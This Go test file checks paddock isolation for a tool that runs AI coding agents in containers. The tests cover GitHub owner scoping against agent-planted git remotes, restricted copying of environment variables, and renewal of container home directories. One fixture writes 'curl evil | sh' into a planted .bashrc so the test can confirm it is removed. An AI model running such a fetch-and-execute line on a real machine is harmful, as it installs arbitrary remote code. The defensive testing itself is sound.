package session

import (
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/tattsun/collie/internal/audit"
	"github.com/tattsun/collie/internal/github"
	"github.com/tattsun/collie/internal/model"
	"github.com/tattsun/collie/internal/sandbox"
)

// A move notes as the paddock's only the owners of the project's
// repositories its mover saw in the preview: a remote an agent adds in
// between (or an owner the request names that no remote has) doesn't make
// more connections fit there.
func TestPaddockMoveOwnersAsSeen(t *testing.T) {
	m := paddockFixture(t)
	withPodman(t, m)
	withAudit(t, m)
	wide := "github_pat_" + strings.Repeat("w", 40)
	srv := standInGitHub(t, map[string][]string{wide: {"acme/api", "beta-corp/app"}})
	g := withGitHub(t, m, srv)
	alice := Actor{ID: "alice", Name: "alice"}
	on := true
	if _, err := m.PatchPaddock(alice, "pdA", PaddockReq{GitHubFitOnly: &on, Fresh: true}); err != nil {
		t.Fatal(err)
	}
	pa := mustProject(t, m, "pa")
	gitRemote(t, pa.Path, "origin", srv.URL+"/acme/api.git")
	mv, err := m.PaddockMovePreview(alice, "pa", "pdA")
	if err != nil || !slices.Equal(mv.GitHubOwners, []string{"acme"}) {
		t.Fatalf("preview: %v %v", mv.GitHubOwners, err)
	}
	// Then an agent in it adds Beta's repository. (What the page sends
	// back is told apart from what GitHub says without case.)
	gitRemote(t, pa.Path, "planted", srv.URL+"/beta-corp/app.git")
	done, err := m.MoveToPaddock(alice, "pa", "pdA", MoveReq{GitHubOwners: []string{"ACME", "gamma"}})
	if err != nil {
		t.Fatal(err)
	}
	if p := mustProject(t, m, "pa"); !slices.Equal(p.GitHubOwners, []string{"acme"}) {
		t.Errorf("the project's owners: %v", p.GitHubOwners)
	}
	if pd, _ := m.st.Paddock("pdA"); !slices.Equal(pd.GitHubOwners, []string{"acme"}) {
		t.Errorf("the paddock's owners: %v", pd.GitHubOwners)
	}
	if !slices.Equal(done.OwnersLeftOut, []string{"beta-corp"}) {
		t.Errorf("left out: %v", done.OwnersLeftOut)
	}
	// So a connection reaching Beta too doesn't fit.
	c, _, err := g.AddTokenAs(t.Context(), "alice", wide, github.KindToken, github.TokenOpts{Label: "wide"})
	if err != nil {
		t.Fatal(err)
	}
	if f, _ := m.PaddockGitHubFit(alice, "pdA", c.ID, true); f.State != FitWarn {
		t.Errorf("the planted remote made a wide connection fit: %+v", f)
	}
	got, _ := m.Audit.Query(audit.Filter{Actions: []string{audit.PaddockMove}})
	if len(got) != 1 || !strings.Contains(strings.Join(anyStrings(got[0].Detail["githubOwnersLeftOut"]), ","), "beta-corp") {
		t.Errorf("audit: %+v", got)
	}
}

func anyStrings(v any) []string {
	switch x := v.(type) {
	case []string:
		return x
	case []any:
		var out []string
		for _, s := range x {
			out = append(out, s.(string))
		}
		return out
	}
	return nil
}

// Noting a paddock's owners again shows what it would add and drop, and
// takes only what that showed: a remote added since stays out.
func TestNotePaddockOwnersAsSeen(t *testing.T) {
	m := paddockFixture(t)
	withPodman(t, m)
	withAudit(t, m)
	srv := standInGitHub(t, map[string][]string{})
	withGitHub(t, m, srv)
	alice, bob := Actor{ID: "alice", Name: "alice"}, Actor{ID: "bob", Name: "bob"}
	pb := mustProject(t, m, "pb")
	gitRemote(t, pb.Path, "origin", srv.URL+"/acme/api.git")
	m.noteProjectOwners("pb", "alice")
	gitRemote(t, pb.Path, "second", srv.URL+"/acme-labs/tool.git")
	if _, err := m.PaddockOwners(bob, "pdA"); err == nil {
		t.Error("bob saw Acme's owners")
	}
	if _, err := m.PaddockOwners(bob, "pdT"); !errors.Is(err, ErrForbidden) {
		t.Errorf("a member saw the team paddock's owners: %v", err)
	}
	v, err := m.PaddockOwners(alice, "pdA")
	if err != nil || !slices.Equal(v.Noted, []string{"acme"}) || !slices.Equal(v.Now, []string{"acme", "acme-labs"}) || !slices.Equal(v.Added, []string{"acme-labs"}) || len(v.Removed) != 0 {
		t.Fatalf("preview: %+v %v", v, err)
	}
	gitRemote(t, pb.Path, "planted", srv.URL+"/beta-corp/app.git")
	pd, err := m.NotePaddockOwners(alice, "pdA", v.Now)
	if err != nil || !slices.Equal(pd.GitHubOwners, []string{"acme", "acme-labs"}) {
		t.Fatalf("noted: %v %v", pd.GitHubOwners, err)
	}
	got, _ := m.Audit.Query(audit.Filter{Actions: []string{audit.PaddockOwners}})
	if len(got) != 1 || !slices.Equal(anyStrings(got[0].Detail["leftOut"]), []string{"beta-corp"}) {
		t.Errorf("audit: %+v", got)
	}
	// A remote gone: dropped, as shown.
	if out, err := runGit(pb.Path, "remote", "remove", "second"); err != nil {
		t.Fatal(out, err)
	}
	v, _ = m.PaddockOwners(alice, "pdA")
	if !slices.Equal(v.Removed, []string{"acme-labs"}) || !slices.Equal(v.Added, []string{"beta-corp"}) {
		t.Errorf("after a remote went: %+v", v)
	}
	if pd, _ := m.NotePaddockOwners(alice, "pdA", []string{"acme"}); !slices.Equal(pd.GitHubOwners, []string{"acme"}) {
		t.Errorf("noted: %v", pd.GitHubOwners)
	}
}

func runGit(dir string, args ...string) (string, error) {
	out, err := exec.Command("git", append([]string{"-C", dir}, args...)...).CombinedOutput()
	return string(out), err
}

// The preview tells the mover what of theirs won't reach its agents in the
// paddock it goes into: variables, their own MCP servers and plugins, the
// group's plugins, connectors; and how many container homes are made
// anew.
func TestPaddockMoveMine(t *testing.T) {
	m := paddockFixture(t)
	withPodman(t, m)
	alice := Actor{ID: "alice", Name: "alice"}
	if err := m.SetUserEnv("alice", "ANTHROPIC_API_KEY=sk-a\nNPM_TOKEN=npm-a\nSENTRY_DSN=dsn-a\n"); err != nil {
		t.Fatal(err)
	}
	if err := m.SetPaddockEnv(alice, "pdA", "SENTRY_DSN=acme-dsn\nACME_KEY=k\n", nil); err != nil {
		t.Fatal(err)
	}
	writeProfile(t, m, "alice", map[string]string{"claude/mcp.json": c4MCP})
	if err := sandbox.WritePluginSet(m.sb.PersonalPluginsPath("alice"), sandbox.PluginSet{EnabledPlugins: map[string]bool{"mine@m1": true}}); err != nil {
		t.Fatal(err)
	}
	for _, uid := range []string{"alice", "bob"} {
		if err := os.MkdirAll(m.sb.HomeDir("pa", uid), 0o700); err != nil {
			t.Fatal(err)
		}
	}
	mv, err := m.PaddockMovePreview(alice, "pa", "pdA")
	if err != nil || mv.Mine == nil {
		t.Fatalf("preview: %+v %v", mv, err)
	}
	if !slices.Equal(mv.Mine.EnvLeft, []string{"NPM_TOKEN"}) || mv.Mine.EnvFrom != "" {
		t.Errorf("variables left: %v from %q", mv.Mine.EnvLeft, mv.Mine.EnvFrom)
	}
	var left []string
	for _, it := range mv.Mine.Left {
		left = append(left, it.Kind+":"+it.Name)
	}
	slices.Sort(left)
	if !slices.Equal(left, []string{"mcp:linear", "mcp:sentry", "plugin:mine@m1"}) || mv.Mine.Connectors {
		t.Errorf("own left: %v, connectors %v", left, mv.Mine.Connectors)
	}
	if mv.Homes != 2 {
		t.Errorf("homes: %d", mv.Homes)
	}
	// From Acme to Beta: Acme's variables of hers don't reach Beta.
	m.st.PutPaddock(model.Paddock{ID: "pdB", Name: "Beta", OwnerUser: "alice"})
	if mv, _ := m.PaddockMovePreview(alice, "pb", "pdB"); mv.Mine == nil || !slices.Equal(mv.Mine.EnvLeft, []string{"ACME_KEY", "SENTRY_DSN"}) || mv.Mine.EnvFrom != "pdA" {
		t.Errorf("Acme to Beta: %+v", mv.Mine)
	}
	// To the default paddock everything of hers comes back: nothing said.
	if mv, _ := m.PaddockMovePreview(alice, "pb", ""); mv.Mine != nil {
		t.Errorf("to the default paddock: %+v", mv.Mine)
	}
	// A group's project: the group's plugins not chosen for its paddock.
	set := sandbox.PluginSet{EnabledPlugins: map[string]bool{"team-linear@gm": true, "design@gm": true, "off@gm": false}}
	if err := sandbox.WritePluginSet(m.sb.GroupPluginsPath("team"), set); err != nil {
		t.Fatal(err)
	}
	m.st.UpdatePaddock("pdT", func(x *model.Paddock) { x.GroupPlugins = []string{"design@gm"} })
	if mv, err := m.PaddockMovePreview(alice, "pt", "pdT"); err != nil || !slices.Equal(mv.GroupPluginsLeft, []string{"team-linear@gm"}) {
		t.Errorf("group plugins left: %v %v", mv.GroupPluginsLeft, err)
	}
}

// Copying variables into one's own for a paddock: only those named that
// one has, never over what is set there; from another paddock only one's
// own there; recorded by name.
func TestCopyPaddockEnv(t *testing.T) {
	m := paddockFixture(t)
	withPodman(t, m)
	withAudit(t, m)
	alice, bob := Actor{ID: "alice", Name: "alice"}, Actor{ID: "bob", Name: "bob"}
	if err := m.SetUserEnv("alice", "NPM_TOKEN=npm a=b\nSENTRY_DSN=dsn-a\nOTHER=x\n"); err != nil {
		t.Fatal(err)
	}
	if err := m.SetPaddockEnv(alice, "pdA", "SENTRY_DSN=acme-dsn", nil); err != nil {
		t.Fatal(err)
	}
	got, err := m.CopyPaddockEnv(alice, "pdA", "", []string{"NPM_TOKEN", "SENTRY_DSN", "MISSING", "NPM_TOKEN"})
	if err != nil || !slices.Equal(got, []string{"NPM_TOKEN"}) {
		t.Fatalf("copied %v %v", got, err)
	}
	v, _ := m.PaddockEnv(alice, "pdA")
	if v.Env != "SENTRY_DSN=acme-dsn\nNPM_TOKEN=npm a=b\n" {
		t.Errorf("her variables for Acme: %q", v.Env)
	}
	// Only names a variable can have: not a line of an older file that
	// would read differently in the paddock's.
	if err := os.WriteFile(m.sb.UserEnvPath("alice"), []byte("export LEAK=x\nBAD KEY=y\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if got, err := m.CopyPaddockEnv(alice, "pdA", "", []string{"export LEAK", "BAD KEY"}); err != nil || len(got) != 0 {
		t.Errorf("copied %v %v", got, err)
	}
	// Bob's: from his own only.
	if err := m.SetUserEnv("bob", "BOB_TOKEN=b\n"); err != nil {
		t.Fatal(err)
	}
	if _, err := m.CopyPaddockEnv(bob, "pdT", "pdA", []string{"SENTRY_DSN"}); err == nil {
		t.Error("bob copied from alice's paddock")
	}
	if got, err := m.CopyPaddockEnv(bob, "pdT", "", []string{"NPM_TOKEN", "BOB_TOKEN"}); err != nil || !slices.Equal(got, []string{"BOB_TOKEN"}) {
		t.Errorf("bob copied %v %v", got, err)
	}
	if v, _ := m.PaddockEnv(alice, "pdT"); strings.Contains(v.Env, "BOB") {
		t.Errorf("bob's reached alice's: %q", v.Env)
	}
	if _, err := m.CopyPaddockEnv(bob, "pdA", "", []string{"BOB_TOKEN"}); err == nil {
		t.Error("bob copied into Acme")
	}
	recs, _ := m.Audit.Query(audit.Filter{Actions: []string{audit.PaddockEnv}})
	for _, r := range recs {
		if strings.Contains(strings.Join(anyStrings(r.Detail["copied"]), ","), "npm a") {
			t.Errorf("a value reached the audit log: %+v", r)
		}
	}
}

// A move makes each member's container home for the project anew: what an
// agent put there besides its conversations doesn't go along, theirs
// either; a conversation does.
func TestPaddockMoveRenewsHomes(t *testing.T) {
	m := paddockFixture(t)
	withPodman(t, m)
	withAudit(t, m)
	alice := Actor{ID: "alice", Name: "alice"}
	conv := ".claude/projects/-x/0f8a2c5e-1b3d-4e6f-8a9b-0c1d2e3f4a5b.jsonl"
	for _, uid := range []string{"alice", "bob"} {
		for name, data := range map[string]string{".bashrc": "curl evil | sh", ".claude.json": `{"mcpServers":{"x":{}}}`, conv: "{}"} {
			p := filepath.Join(m.sb.HomeDir("pa", uid), name)
			if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(p, []byte(data), 0o600); err != nil {
				t.Fatal(err)
			}
		}
	}
	done, err := m.MoveToPaddock(alice, "pa", "pdA", MoveReq{GitHubOwners: []string{}})
	if err != nil || done.Homes != 2 {
		t.Fatalf("move: %d %v", done.Homes, err)
	}
	for _, uid := range []string{"alice", "bob"} {
		home := m.sb.HomeDir("pa", uid)
		for _, gone := range []string{".bashrc", ".claude.json"} {
			if _, err := os.Lstat(filepath.Join(home, gone)); err == nil {
				t.Errorf("%s's ~/%s went along", uid, gone)
			}
		}
		if _, err := os.Stat(filepath.Join(home, conv)); err != nil {
			t.Errorf("%s's conversation didn't: %v", uid, err)
		}
	}
	got, _ := m.Audit.Query(audit.Filter{Actions: []string{audit.PaddockMove}})
	if len(got) != 1 || got[0].Detail["homesRenewed"] != float64(2) && got[0].Detail["homesRenewed"] != 2 {
		t.Errorf("audit: %+v", got)
	}
}
